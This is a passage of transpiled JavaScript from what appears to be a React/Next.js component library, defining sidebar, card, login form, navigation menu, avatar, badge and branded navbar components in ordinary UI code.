                                                        className: "truncate",
                                                        children: category.name
                                                    }),
                                                    /* @__PURE__ */ (0, import_jsx_runtime15.jsx)("span", {
                                                        className: "ml-auto text-xs text-muted-foreground",
                                                        children: category.properties.length
                                                    })
                                                ]
                                            })
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime15.jsx)(CollapsibleTrigger2, {
                                            asChild: true,
                                            children: /* @__PURE__ */ (0, import_jsx_runtime15.jsx)(SidebarMenuAction, {
                                                className: "left-2 bg-sidebar-accent text-sidebar-accent-foreground data-[state=open]:rotate-90",
                                                showOnHover: true,
                                                onClick: function() {
                                                    return toggleCategory(category.name);
                                                },
                                                children: /* @__PURE__ */ (0, import_jsx_runtime15.jsx)(import_react_icons3.ChevronRightIcon, {})
                                            })
                                        }),
                                        /* @__PURE__ */ (0, import_jsx_runtime15.jsx)(CollapsibleContent2, {
                                            children: /* @__PURE__ */ (0, import_jsx_runtime15.jsxs)(SidebarMenuSub, {
                                                children: [
                                                    category.properties.slice(0, maxPropertiesPerCategory).map(function(property) {
                                                        return /* @__PURE__ */ (0, import_jsx_runtime15.jsx)(SidebarMenuSubItem, {
                                                            children: /* @__PURE__ */ (0, import_jsx_runtime15.jsx)(SidebarMenuSubButton, {
                                                                asChild: true,
                                                                className: "py-1",
                                                                children: /* @__PURE__ */ (0, import_jsx_runtime15.jsxs)("a", {
                                                                    href: property.url,
                                                                    children: [
                                                                        property.icon || /* @__PURE__ */ (0, import_jsx_runtime15.jsx)(import_lucide_react6.Home, {
                                                                            className: "h-3 w-3 mr-2 text-muted-foreground"
                                                                        }),
                                                                        /* @__PURE__ */ (0, import_jsx_runtime15.jsx)("span", {
                                                                            className: "truncate",
                                                                            children: property.name
                                                                        })
                                                                    ]
                                                                })
                                                            })
                                                        }, property.name);
                                                    }),
                                                    category.properties.length > maxPropertiesPerCategory && /* @__PURE__ */ (0, import_jsx_runtime15.jsx)(SidebarMenuSubItem, {
                                                        children: /* @__PURE__ */ (0, import_jsx_runtime15.jsxs)(SidebarMenuSubButton, {
                                                            className: "text-sidebar-foreground/70 py-1",
                                                            children: [
                                                                /* @__PURE__ */ (0, import_jsx_runtime15.jsx)(import_react_icons3.ChevronRightIcon, {
                                                                    className: "mr-2"
                                                                }),
                                                                /* @__PURE__ */ (0, import_jsx_runtime15.jsxs)("span", {
                                                                    children: [
                                                                        "View",
                                                                        " ",
                                                                        category.properties.length - maxPropertiesPerCategory,
                                                                        " ",
                                                                        "more"
                                                                    ]
                                                                })
                                                            ]
                                                        })
                                                    })
                                                ]
                                            })
                                        })
                                    ]
                                })
                            }, category.name);
                        }),
                        remainingCategories > 0 && /* @__PURE__ */ (0, import_jsx_runtime15.jsx)(SidebarMenuItem, {
                            children: /* @__PURE__ */ (0, import_jsx_runtime15.jsxs)(SidebarMenuButton, {
                                className: "text-sidebar-foreground/70 py-1.5",
                                children: [
                                    /* @__PURE__ */ (0, import_jsx_runtime15.jsx)(import_react_icons3.ChevronRightIcon, {
                                        className: "mr-2"
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime15.jsxs)("span", {
                                        children: [
                                            "View ",
                                            remainingCategories,
                                            " more categories"
                                        ]
                                    })
                                ]
                            })
                        })
                    ]
                })
            })
        ]
    });
}
// src/components/sidebar/sidebar-left.tsx
var import_jsx_runtime16 = require("react/jsx-runtime");
function SidebarLeft(_param) {
    var _param_logoLight = _param.logoLight, logoLight = _param_logoLight === void 0 ? "/logo.svg" : _param_logoLight, _param_logoDark = _param.logoDark, logoDark = _param_logoDark === void 0 ? "/logo-dark.svg" : _param_logoDark, navMainItems = _param.navMainItems, navSecondaryItems = _param.navSecondaryItems, historyItems = _param.historyItems, listingItems = _param.listingItems, _param_maxMainItems = _param.maxMainItems, maxMainItems = _param_maxMainItems === void 0 ? 6 : _param_maxMainItems, _param_maxSecondaryItems = _param.maxSecondaryItems, maxSecondaryItems = _param_maxSecondaryItems === void 0 ? 4 : _param_maxSecondaryItems, _param_maxHistoryItems = _param.maxHistoryItems, maxHistoryItems = _param_maxHistoryItems === void 0 ? 4 : _param_maxHistoryItems, _param_maxListingCategories = _param.maxListingCategories, maxListingCategories = _param_maxListingCategories === void 0 ? 3 : _param_maxListingCategories, _param_maxPropertiesPerCategory = _param.maxPropertiesPerCategory, maxPropertiesPerCategory = _param_maxPropertiesPerCategory === void 0 ? 2 : _param_maxPropertiesPerCategory, props = _object_without_properties(_param, [
        "logoLight",
        "logoDark",
        "navMainItems",
        "navSecondaryItems",
        "historyItems",
        "listingItems",
        "maxMainItems",
        "maxSecondaryItems",
        "maxHistoryItems",
        "maxListingCategories",
        "maxPropertiesPerCategory"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime16.jsxs)(Sidebar, _object_spread_props(_object_spread({
        className: "border-r-0 w-64"
    }, props), {
        children: [
            /* @__PURE__ */ (0, import_jsx_runtime16.jsxs)(SidebarHeader, {
                className: "h-auto py-2",
                children: [
                    /* @__PURE__ */ (0, import_jsx_runtime16.jsxs)("div", {
                        className: "m-2",
                        children: [
                            /* @__PURE__ */ (0, import_jsx_runtime16.jsx)(import_image2.default, {
                                src: logoLight,
                                alt: "Logo",
                                width: 120,
                                height: 40,
                                className: "dark:hidden"
                            }),
                            /* @__PURE__ */ (0, import_jsx_runtime16.jsx)(import_image2.default, {
                                src: logoDark,
                                alt: "Logo",
                                width: 120,
                                height: 40,
                                className: "hidden dark:block"
                            })
                        ]
                    }),
                    navMainItems && /* @__PURE__ */ (0, import_jsx_runtime16.jsx)(NavMain, {
                        items: navMainItems,
                        maxItems: maxMainItems
                    })
                ]
            }),
            /* @__PURE__ */ (0, import_jsx_runtime16.jsxs)(SidebarContent, {
                className: "overflow-y-auto",
                children: [
                    historyItems && /* @__PURE__ */ (0, import_jsx_runtime16.jsx)(NavHistory, {
                        history: historyItems,
                        maxItems: maxHistoryItems
                    }),
                    listingItems && /* @__PURE__ */ (0, import_jsx_runtime16.jsx)(NavListings, {
                        listings: listingItems,
                        maxCategories: maxListingCategories,
                        maxPropertiesPerCategory: maxPropertiesPerCategory
                    }),
                    navSecondaryItems && /* @__PURE__ */ (0, import_jsx_runtime16.jsx)(NavSecondary, {
                        items: navSecondaryItems,
                        maxItems: maxSecondaryItems,
                        className: "mt-auto"
                    })
                ]
            }),
            /* @__PURE__ */ (0, import_jsx_runtime16.jsx)(SidebarRail, {})
        ]
    }));
}
// src/components/ui/card.tsx
var React10 = __toESM(require("react"));
var import_jsx_runtime17 = require("react/jsx-runtime");
var Card = React10.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime17.jsx)("div", _object_spread({
        ref: ref,
        className: cn("rounded-xl border bg-card text-card-foreground shadow", className)
    }, props));
});
Card.displayName = "Card";
var CardHeader = React10.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime17.jsx)("div", _object_spread({
        ref: ref,
        className: cn("flex flex-col space-y-1.5 p-6", className)
    }, props));
});
CardHeader.displayName = "CardHeader";
var CardTitle = React10.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime17.jsx)("div", _object_spread({
        ref: ref,
        className: cn("font-semibold leading-none tracking-tight", className)
    }, props));
});
CardTitle.displayName = "CardTitle";
var CardDescription = React10.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime17.jsx)("div", _object_spread({
        ref: ref,
        className: cn("text-sm text-muted-foreground", className)
    }, props));
});
CardDescription.displayName = "CardDescription";
var CardContent = React10.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime17.jsx)("div", _object_spread({
        ref: ref,
        className: cn("p-6 pt-0", className)
    }, props));
});
CardContent.displayName = "CardContent";
var CardFooter = React10.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime17.jsx)("div", _object_spread({
        ref: ref,
        className: cn("flex items-center p-6 pt-0", className)
    }, props));
});
CardFooter.displayName = "CardFooter";
// src/components/ui/label.tsx
var React11 = __toESM(require("react"));
var LabelPrimitive = __toESM(require("@radix-ui/react-label"));
var import_class_variance_authority4 = require("class-variance-authority");
var import_jsx_runtime18 = require("react/jsx-runtime");
var labelVariants = (0, import_class_variance_authority4.cva)("text-sm font-medium leading-none peer-disabled:cursor-not-allowed peer-disabled:opacity-70");
var Label2 = React11.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime18.jsx)(LabelPrimitive.Root, _object_spread({
        ref: ref,
        className: cn(labelVariants(), className)
    }, props));
});
Label2.displayName = LabelPrimitive.Root.displayName;
// src/components/login/login-form.tsx
var import_react4 = require("react");
var import_jsx_runtime19 = require("react/jsx-runtime");
function LoginForm(_param) {
    var className = _param.className, onEmailLogin = _param.onEmailLogin, onGoogleLogin = _param.onGoogleLogin, onForgotPassword = _param.onForgotPassword, onSignUp = _param.onSignUp, _param_backgroundImage = _param.backgroundImage, backgroundImage = _param_backgroundImage === void 0 ? "/pic.avif" : _param_backgroundImage, _param_title = _param.title, title = _param_title === void 0 ? "Welcome back" : _param_title, _param_subtitle = _param.subtitle, subtitle = _param_subtitle === void 0 ? "Login to your account" : _param_subtitle, props = _object_without_properties(_param, [
        "className",
        "onEmailLogin",
        "onGoogleLogin",
        "onForgotPassword",
        "onSignUp",
        "backgroundImage",
        "title",
        "subtitle"
    ]);
    var _ref = _sliced_to_array((0, import_react4.useState)(""), 2), email = _ref[0], setEmail = _ref[1];
    var _ref1 = _sliced_to_array((0, import_react4.useState)(""), 2), password = _ref1[0], setPassword = _ref1[1];
    var _ref2 = _sliced_to_array((0, import_react4.useState)(false), 2), loading = _ref2[0], setLoading = _ref2[1];
    var _ref3 = _sliced_to_array((0, import_react4.useState)(null), 2), error = _ref3[0], setError = _ref3[1];
    var handleEmailLogin = /*#__PURE__*/ function() {
        var _ref = _async_to_generator(function(e) {
            var error2;
            return _ts_generator(this, function(_state) {
                switch(_state.label){
                    case 0:
                        e.preventDefault();
                        if (!onEmailLogin) return [
                            2
                        ];
                        setLoading(true);
                        setError(null);
                        _state.label = 1;
                    case 1:
                        _state.trys.push([
                            1,
                            3,
                            4,
                            5
                        ]);
                        return [
                            4,
                            onEmailLogin(email, password)
                        ];
                    case 2:
                        _state.sent();
                        return [
                            3,
                            5
                        ];
                    case 3:
                        error2 = _state.sent();
                        setError(error2.message || "An error occurred during login");
                        return [
                            3,
                            5
                        ];
                    case 4:
                        setLoading(false);
                        return [
                            7
                        ];
                    case 5:
                        return [
                            2
                        ];
                }
            });
        });
        return function handleEmailLogin(e) {
            return _ref.apply(this, arguments);
        };
    }();
    var handleGoogleLogin = /*#__PURE__*/ function() {
        var _ref = _async_to_generator(function() {
            var error2;
            return _ts_generator(this, function(_state) {
                switch(_state.label){
                    case 0:
                        if (!onGoogleLogin) return [
                            2
                        ];
                        _state.label = 1;
                    case 1:
                        _state.trys.push([
                            1,
                            3,
                            ,
                            4
                        ]);
                        return [
                            4,
                            onGoogleLogin()
                        ];
                    case 2:
                        _state.sent();
                        return [
                            3,
                            4
                        ];
                    case 3:
                        error2 = _state.sent();
                        setError(error2.message || "An error occurred during Google login");
                        return [
                            3,
                            4
                        ];
                    case 4:
                        return [
                            2
                        ];
                }
            });
        });
        return function handleGoogleLogin() {
            return _ref.apply(this, arguments);
        };
    }();
    return /* @__PURE__ */ (0, import_jsx_runtime19.jsxs)("div", _object_spread_props(_object_spread({
        className: cn("flex flex-col gap-6", className)
    }, props), {
        children: [
            /* @__PURE__ */ (0, import_jsx_runtime19.jsx)(Card, {
                className: "overflow-hidden",
                children: /* @__PURE__ */ (0, import_jsx_runtime19.jsxs)(CardContent, {
                    className: "grid p-0 md:grid-cols-2",
                    children: [
                        /* @__PURE__ */ (0, import_jsx_runtime19.jsx)("form", {
                            className: "p-6 md:p-8",
                            onSubmit: handleEmailLogin,
                            children: /* @__PURE__ */ (0, import_jsx_runtime19.jsxs)("div", {
                                className: "flex flex-col gap-6",
                                children: [
                                    /* @__PURE__ */ (0, import_jsx_runtime19.jsxs)("div", {
                                        className: "flex flex-col items-center text-center",
                                        children: [
                                            /* @__PURE__ */ (0, import_jsx_runtime19.jsx)("h1", {
                                                className: "text-2xl font-bold",
                                                children: title
                                            }),
                                            /* @__PURE__ */ (0, import_jsx_runtime19.jsx)("p", {
                                                className: "text-balance text-muted-foreground",
                                                children: subtitle
                                            })
                                        ]
                                    }),
                                    error && /* @__PURE__ */ (0, import_jsx_runtime19.jsx)("div", {
                                        className: "bg-red-50 text-red-600 p-3 rounded-md text-sm",
                                        children: error
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime19.jsxs)("div", {
                                        className: "grid gap-2",
                                        children: [
                                            /* @__PURE__ */ (0, import_jsx_runtime19.jsx)(Label2, {
                                                htmlFor: "email",
                                                children: "Email"
                                            }),
                                            /* @__PURE__ */ (0, import_jsx_runtime19.jsx)(Input, {
                                                id: "email",
                                                type: "email",
                                                placeholder: "m@example.com",
                                                required: true,
                                                value: email,
                                                onChange: function(e) {
                                                    return setEmail(e.target.value);
                                                }
                                            })
                                        ]
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime19.jsxs)("div", {
                                        className: "grid gap-2",
                                        children: [
                                            /* @__PURE__ */ (0, import_jsx_runtime19.jsxs)("div", {
                                                className: "flex items-center",
                                                children: [
                                                    /* @__PURE__ */ (0, import_jsx_runtime19.jsx)(Label2, {
                                                        htmlFor: "password",
                                                        children: "Password"
                                                    }),
                                                    /* @__PURE__ */ (0, import_jsx_runtime19.jsx)("a", {
                                                        href: "#",
                                                        className: "ml-auto text-sm underline-offset-2 hover:underline",
                                                        onClick: function(e) {
                                                            e.preventDefault();
                                                            onForgotPassword === null || onForgotPassword === void 0 ? void 0 : onForgotPassword();
                                                        },
                                                        children: "Forgot your password?"
                                                    })
                                                ]
                                            }),
                                            /* @__PURE__ */ (0, import_jsx_runtime19.jsx)(Input, {
                                                id: "password",
                                                type: "password",
                                                required: true,
                                                value: password,
                                                onChange: function(e) {
                                                    return setPassword(e.target.value);
                                                }
                                            })
                                        ]
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime19.jsx)(Button, {
                                        type: "submit",
                                        className: "w-full",
                                        disabled: loading,
                                        children: loading ? "Signing in..." : "Sign in"
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime19.jsx)("div", {
                                        className: "relative text-center text-sm after:absolute after:inset-0 after:top-1/2 after:z-0 after:flex after:items-center after:border-t after:border-border",
                                        children: /* @__PURE__ */ (0, import_jsx_runtime19.jsx)("span", {
                                            className: "relative z-10 bg-background px-2 text-muted-foreground",
                                            children: "Or continue with"
                                        })
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime19.jsx)("div", {
                                        className: "grid grid-cols-1 gap-4",
                                        children: /* @__PURE__ */ (0, import_jsx_runtime19.jsxs)(Button, {
                                            variant: "outline",
                                            className: "w-full",
                                            onClick: handleGoogleLogin,
                                            type: "button",
                                            children: [
                                                /* @__PURE__ */ (0, import_jsx_runtime19.jsx)("svg", {
                                                    xmlns: "http://www.w3.org/2000/svg",
                                                    viewBox: "0 0 24 24",
                                                    className: "w-5 h-5 mr-2",
                                                    children: /* @__PURE__ */ (0, import_jsx_runtime19.jsx)("path", {
                                                        d: "M12.48 10.92v3.28h7.84c-.24 1.84-.853 3.187-1.787 4.133-1.147 1.147-2.933 2.4-6.053 2.4-4.827 0-8.6-3.893-8.6-8.72s3.773-8.72 8.6-8.72c2.6 0 4.507 1.027 5.907 2.347l2.307-2.307C18.747 1.44 16.133 0 12.48 0 5.867 0 .307 5.387.307 12s5.56 12 12.173 12c3.573 0 6.267-1.173 8.373-3.36 2.16-2.16 2.84-5.213 2.84-7.667 0-.76-.053-1.467-.173-2.053H12.48z",
                                                        fill: "currentColor"
                                                    })
                                                }),
                                                "Continue with Google"
                                            ]
                                        })
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime19.jsxs)("div", {
                                        className: "text-center text-sm",
                                        children: [
                                            "Don't have an account?",
                                            " ",
                                            /* @__PURE__ */ (0, import_jsx_runtime19.jsx)("a", {
                                                href: "#",
                                                className: "underline underline-offset-4",
                                                onClick: function(e) {
                                                    e.preventDefault();
                                                    onSignUp === null || onSignUp === void 0 ? void 0 : onSignUp();
                                                },
                                                children: "Sign up"
                                            })
                                        ]
                                    })
                                ]
                            })
                        }),
                        /* @__PURE__ */ (0, import_jsx_runtime19.jsx)("div", {
                            className: "relative hidden bg-muted md:block",
                            children: /* @__PURE__ */ (0, import_jsx_runtime19.jsx)("img", {
                                src: backgroundImage,
                                alt: "Image",
                                className: "absolute inset-0 h-full w-full object-cover dark:brightness-[0.2] dark:grayscale"
                            })
                        })
                    ]
                })
            }),
            /* @__PURE__ */ (0, import_jsx_runtime19.jsxs)("div", {
                className: "text-balance text-center text-xs text-muted-foreground [&_a]:underline [&_a]:underline-offset-4 hover:[&_a]:text-primary",
                children: [
                    "By clicking continue, you agree to our ",
                    /* @__PURE__ */ (0, import_jsx_runtime19.jsx)("a", {
                        href: "#",
                        children: "Terms of Service"
                    }),
                    " ",
                    "and ",
                    /* @__PURE__ */ (0, import_jsx_runtime19.jsx)("a", {
                        href: "#",
                        children: "Privacy Policy"
                    }),
                    "."
                ]
            })
        ]
    }));
}
// src/components/reva-navbar/reva-navbar.tsx
var React14 = __toESM(require("react"));
var import_link3 = __toESM(require("next/link"));
var import_navigation2 = require("next/navigation");
var import_lucide_react7 = require("lucide-react");
// src/components/ui/navigation-menu.tsx
var React12 = __toESM(require("react"));
var NavigationMenuPrimitive = __toESM(require("@radix-ui/react-navigation-menu"));
var import_class_variance_authority5 = require("class-variance-authority");
var import_react_icons4 = require("@radix-ui/react-icons");
var import_jsx_runtime20 = require("react/jsx-runtime");
var NavigationMenu = React12.forwardRef(function(_param, ref) {
    var className = _param.className, children = _param.children, props = _object_without_properties(_param, [
        "className",
        "children"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime20.jsxs)(NavigationMenuPrimitive.Root, _object_spread_props(_object_spread({
        ref: ref,
        className: cn("relative z-10 flex max-w-max flex-1 items-center justify-center", className)
    }, props), {
        children: [
            children,
            /* @__PURE__ */ (0, import_jsx_runtime20.jsx)(NavigationMenuViewport, {})
        ]
    }));
});
NavigationMenu.displayName = NavigationMenuPrimitive.Root.displayName;
var NavigationMenuList = React12.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime20.jsx)(NavigationMenuPrimitive.List, _object_spread({
        ref: ref,
        className: cn("group flex flex-1 list-none items-center justify-center space-x-1", className)
    }, props));
});
NavigationMenuList.displayName = NavigationMenuPrimitive.List.displayName;
var NavigationMenuItem = NavigationMenuPrimitive.Item;
var navigationMenuTriggerStyle = (0, import_class_variance_authority5.cva)("group inline-flex h-9 w-max items-center justify-center rounded-md bg-background px-4 py-2 text-sm font-medium transition-colors hover:bg-accent hover:text-accent-foreground focus:bg-accent focus:text-accent-foreground focus:outline-none disabled:pointer-events-none disabled:opacity-50 data-[state=open]:text-accent-foreground data-[state=open]:bg-accent/50 data-[state=open]:hover:bg-accent data-[state=open]:focus:bg-accent");
var NavigationMenuTrigger = React12.forwardRef(function(_param, ref) {
    var className = _param.className, children = _param.children, props = _object_without_properties(_param, [
        "className",
        "children"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime20.jsxs)(NavigationMenuPrimitive.Trigger, _object_spread_props(_object_spread({
        ref: ref,
        className: cn(navigationMenuTriggerStyle(), "group", className)
    }, props), {
        children: [
            children,
            " ",
            /* @__PURE__ */ (0, import_jsx_runtime20.jsx)(import_react_icons4.ChevronDownIcon, {
                className: "relative top-[1px] ml-1 h-3 w-3 transition duration-300 group-data-[state=open]:rotate-180",
                "aria-hidden": "true"
            })
        ]
    }));
});
NavigationMenuTrigger.displayName = NavigationMenuPrimitive.Trigger.displayName;
var NavigationMenuContent = React12.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime20.jsx)(NavigationMenuPrimitive.Content, _object_spread({
        ref: ref,
        className: cn("left-0 top-0 w-full data-[motion^=from-]:animate-in data-[motion^=to-]:animate-out data-[motion^=from-]:fade-in data-[motion^=to-]:fade-out data-[motion=from-end]:slide-in-from-right-52 data-[motion=from-start]:slide-in-from-left-52 data-[motion=to-end]:slide-out-to-right-52 data-[motion=to-start]:slide-out-to-left-52 md:absolute md:w-auto ", className)
    }, props));
});
NavigationMenuContent.displayName = NavigationMenuPrimitive.Content.displayName;
var NavigationMenuLink = NavigationMenuPrimitive.Link;
var NavigationMenuViewport = React12.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime20.jsx)("div", {
        className: cn("absolute left-0 top-full flex justify-center"),
        children: /* @__PURE__ */ (0, import_jsx_runtime20.jsx)(NavigationMenuPrimitive.Viewport, _object_spread({
            className: cn("origin-top-center relative mt-1.5 h-[var(--radix-navigation-menu-viewport-height)] w-full overflow-hidden rounded-md border bg-popover text-popover-foreground shadow data-[state=open]:animate-in data-[state=closed]:animate-out data-[state=closed]:zoom-out-95 data-[state=open]:zoom-in-90 md:w-[var(--radix-navigation-menu-viewport-width)]", className),
            ref: ref
        }, props))
    });
});
NavigationMenuViewport.displayName = NavigationMenuPrimitive.Viewport.displayName;
var NavigationMenuIndicator = React12.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime20.jsx)(NavigationMenuPrimitive.Indicator, _object_spread_props(_object_spread({
        ref: ref,
        className: cn("top-full z-[1] flex h-1.5 items-end justify-center overflow-hidden data-[state=visible]:animate-in data-[state=hidden]:animate-out data-[state=hidden]:fade-out data-[state=visible]:fade-in", className)
    }, props), {
        children: /* @__PURE__ */ (0, import_jsx_runtime20.jsx)("div", {
            className: "relative top-[60%] h-2 w-2 rotate-45 rounded-tl-sm bg-border shadow-md"
        })
    }));
});
NavigationMenuIndicator.displayName = NavigationMenuPrimitive.Indicator.displayName;
// src/components/ui/avatar.tsx
var React13 = __toESM(require("react"));
var AvatarPrimitive = __toESM(require("@radix-ui/react-avatar"));
var import_jsx_runtime21 = require("react/jsx-runtime");
var Avatar = React13.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime21.jsx)(AvatarPrimitive.Root, _object_spread({
        ref: ref,
        className: cn("relative flex h-10 w-10 shrink-0 overflow-hidden rounded-full", className)
    }, props));
});
Avatar.displayName = AvatarPrimitive.Root.displayName;
var AvatarImage = React13.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime21.jsx)(AvatarPrimitive.Image, _object_spread({
        ref: ref,
        className: cn("aspect-square h-full w-full", className)
    }, props));
});
AvatarImage.displayName = AvatarPrimitive.Image.displayName;
var AvatarFallback = React13.forwardRef(function(_param, ref) {
    var className = _param.className, props = _object_without_properties(_param, [
        "className"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime21.jsx)(AvatarPrimitive.Fallback, _object_spread({
        ref: ref,
        className: cn("flex h-full w-full items-center justify-center rounded-full bg-muted", className)
    }, props));
});
AvatarFallback.displayName = AvatarPrimitive.Fallback.displayName;
// src/components/ui/badge.tsx
var import_class_variance_authority6 = require("class-variance-authority");
var import_jsx_runtime22 = require("react/jsx-runtime");
var badgeVariants = (0, import_class_variance_authority6.cva)("inline-flex items-center rounded-full border px-2.5 py-0.5 text-xs font-semibold transition-colors focus:outline-none focus:ring-2 focus:ring-ring focus:ring-offset-2", {
    variants: {
        variant: {
            default: "border-transparent bg-primary text-primary-foreground hover:bg-primary/80",
            secondary: "border-transparent bg-secondary text-secondary-foreground hover:bg-secondary/80",
            destructive: "border-transparent bg-destructive text-destructive-foreground hover:bg-destructive/80",
            outline: "text-foreground"
        }
    },
    defaultVariants: {
        variant: "default"
    }
});
function Badge(_param) {
    var className = _param.className, variant = _param.variant, props = _object_without_properties(_param, [
        "className",
        "variant"
    ]);
    return /* @__PURE__ */ (0, import_jsx_runtime22.jsx)("div", _object_spread({
        className: cn(badgeVariants({
            variant: variant
        }), className)
    }, props));
}
// src/components/reva-navbar/reva-logo-dark.tsx
var import_next_themes3 = require("next-themes");
var import_image3 = __toESM(require("next/image"));
var import_link2 = __toESM(require("next/link"));
var import_jsx_runtime23 = require("react/jsx-runtime");
function RevaLogo() {
    var resolvedTheme = (0, import_next_themes3.useTheme)().resolvedTheme;
    var isDarkTheme = resolvedTheme === "dark";
    return /* @__PURE__ */ (0, import_jsx_runtime23.jsx)(import_link2.default, {
        href: "/",
        className: "flex items-center",
        children: isDarkTheme ? /* @__PURE__ */ (0, import_jsx_runtime23.jsx)(import_image3.default, {
            src: "/images/reva-logo-dark.svg",
            alt: "REVA",
            width: 100,
            height: 30,
            className: "h-8 w-auto",
            priority: true
        }) : /* @__PURE__ */ (0, import_jsx_runtime23.jsx)(import_image3.default, {
            src: "/images/reva-logo.png",
            alt: "REVA",
            width: 100,
            height: 30,
            className: "h-8 w-auto",
            priority: true
        })
    });
}
// src/components/reva-navbar/reva-navbar.tsx
var import_jsx_runtime24 = require("react/jsx-runtime");
function RevaNavbar(param) {
    var logo = param.logo, _param_items = param.items, items = _param_items === void 0 ? defaultNavItems : _param_items, _param_showSearch = param.showSearch, showSearch = _param_showSearch === void 0 ? false : _param_showSearch, _param_showThemeToggle = param.showThemeToggle, showThemeToggle = _param_showThemeToggle === void 0 ? true : _param_showThemeToggle, _param_showLanguageSelector = param.showLanguageSelector, showLanguageSelector = _param_showLanguageSelector === void 0 ? false : _param_showLanguageSelector, _param_showUserMenu = param.showUserMenu, showUserMenu = _param_showUserMenu === void 0 ? true : _param_showUserMenu, _param_showBalance = param.showBalance, showBalance = _param_showBalance === void 0 ? false : _param_showBalance, _param_showCreateButton = param.showCreateButton, showCreateButton = _param_showCreateButton === void 0 ? false : _param_showCreateButton, _param_showNotifications = param.showNotifications, showNotifications = _param_showNotifications === void 0 ? false : _param_showNotifications, _param_showMessages = param.showMessages, showMessages = _param_showMessages === void 0 ? false : _param_showMessages, _param_balance = param.balance, balance = _param_balance === void 0 ? 0 : _param_balance, user = param.user, _param_languages = param.languages, languages = _param_languages === void 0 ? {
        current: "Eng",
        options: [
            {
                label: "English",
                value: "en"
            },
            {
                label: "Fran\xE7ais",
                value: "fr"
            },
            {
                label: "Espa\xF1ol",
                value: "es"
            }
        ]
    } : _param_languages, onThemeToggle = param.onThemeToggle, onLanguageChange = param.onLanguageChange, onLogout = param.onLogout, onSearch = param.onSearch, className = param.className, _param_isDark = param.isDark, isDark = _param_isDark === void 0 ? false : _param_isDark;
    var pathname = (0, import_navigation2.usePathname)();
    var _React14_useState = _sliced_to_array(React14.useState(false), 2), isSearchOpen = _React14_useState[0], setIsSearchOpen = _React14_useState[1];
    var _React14_useState1 = _sliced_to_array(React14.useState(""), 2), searchQuery = _React14_useState1[0], setSearchQuery = _React14_useState1[1];
    var handleSearch = function(e) {
        e.preventDefault();
        if (onSearch) {
            onSearch(searchQuery);
        }
        setIsSearchOpen(false);
    };
    return /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("header", {
        className: cn("sticky top-0 z-50 w-full border-b bg-background/95 backdrop-blur supports-[backdrop-filter]:bg-background/60", className),
        children: /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)("div", {
            className: "container flex h-16 items-center",
            children: [
                /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(Sheet, {
                    children: [
                        /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(SheetTrigger, {
                            asChild: true,
                            children: /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(Button, {
                                variant: "ghost",
                                size: "icon",
                                className: "mr-2 md:hidden",
                                children: [
                                    /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(import_lucide_react7.Menu, {
                                        className: "h-5 w-5"
                                    }),
                                    /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("span", {
                                        className: "sr-only",
                                        children: "Toggle menu"
                                    })
                                ]
                            })
                        }),
                        /* @__PURE__ */ (0, import_jsx_runtime24.jsxs)(SheetContent, {
                            side: "left",
                            className: "pr-0",
                            children: [
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("div", {
                                    className: "px-7",
                                    children: logo || /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(RevaLogo, {})
                                }),
                                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("div", {
                                    className: "mt-8 flex flex-col gap-4",
                                    children: items.map(function(item, index) {
                                        return /* @__PURE__ */ (0, import_jsx_runtime24.jsx)(MobileNavItem2, {
                                            item: item,
                                            pathname: pathname
                                        }, index);
                                    })
                                })
                            ]
                        })
                    ]
                }),
                /* @__PURE__ */ (0, import_jsx_runtime24.jsx)("div", {
                    className: "mr-4 hidden md:flex",
